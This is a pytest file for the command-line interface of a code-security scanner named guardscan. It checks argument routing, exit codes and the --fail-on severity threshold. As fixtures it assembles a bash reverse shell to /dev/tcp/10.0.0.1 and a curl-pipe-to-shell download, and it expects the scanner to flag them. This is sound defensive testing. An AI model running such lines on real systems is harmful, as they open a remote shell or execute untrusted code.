"""CLI routing and exit codes, exercised through the real entry point in a subprocess."""

from __future__ import annotations

import os
import subprocess
import sys
from pathlib import Path

from guardscan.cli import app
from tests.threats import J


def run_cli(args: list[str], cwd: Path, home: Path) -> subprocess.CompletedProcess[str]:
    env = os.environ | {"GUARDSCAN_HOME": str(home), "NO_COLOR": "1", "COLUMNS": "200"}
    return subprocess.run(
        [sys.executable, "-m", "guardscan", *args],
        cwd=cwd,
        env=env,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=120,
        check=False,
    )


def test_route_inserts_scan_only_for_non_commands() -> None:
    assert app.route([]) == ["scan"]
    assert app.route(["src"]) == ["scan", "src"]
    assert app.route(["--ascii", "."]) == ["scan", "--ascii", "."]
    assert app.route(["scan", "."]) == ["scan", "."]
    assert app.route(["--help"]) == ["--help"]
    assert app.route(["--version"]) == ["--version"]


def test_bare_guardscan_scans_cwd_clean(tmp_path: Path) -> None:
    (tmp_path / "ok.py").write_text("print('hi')\n")
    proc = run_cli([], tmp_path, tmp_path / "home")
    assert proc.returncode == 0, proc.stderr
    assert "CLEAN 1" in proc.stdout and "1 files scanned" in proc.stdout


def test_findings_set_exit_code_and_fail_on(tmp_path: Path) -> None:
    (tmp_path / "x.sh").write_text(J(["bash -i >& /dev/", "tcp/10.0.0.1/1 0>&1\n"]))
    home = tmp_path.parent / f"{tmp_path.name}-home"
    proc = run_cli(["."], tmp_path, home)
    assert proc.returncode == 1
    assert "GS-COM-001" in proc.stdout and "x.sh:1" in proc.stdout
    (tmp_path / "x.sh").write_text(J(["cu", "rl -fsSL https://get.example.com | sh\n"]))
    assert run_cli([".", "--fail-on", "high"], tmp_path, home).returncode == 0
    assert run_cli([".", "--fail-on", "low"], tmp_path, home).returncode == 1


def test_version_help_and_bad_severity(tmp_path: Path) -> None:
    home = tmp_path / "home"
    assert run_cli(["--version"], tmp_path, home).stdout.startswith("guardscan ")
    assert "Scan PATH" in run_cli(["scan", "--help"], tmp_path, home).stdout
    assert run_cli(["--fail-on", "urgent"], tmp_path, home).returncode == 2
    assert run_cli(["does-not-exist"], tmp_path, home).returncode == 2
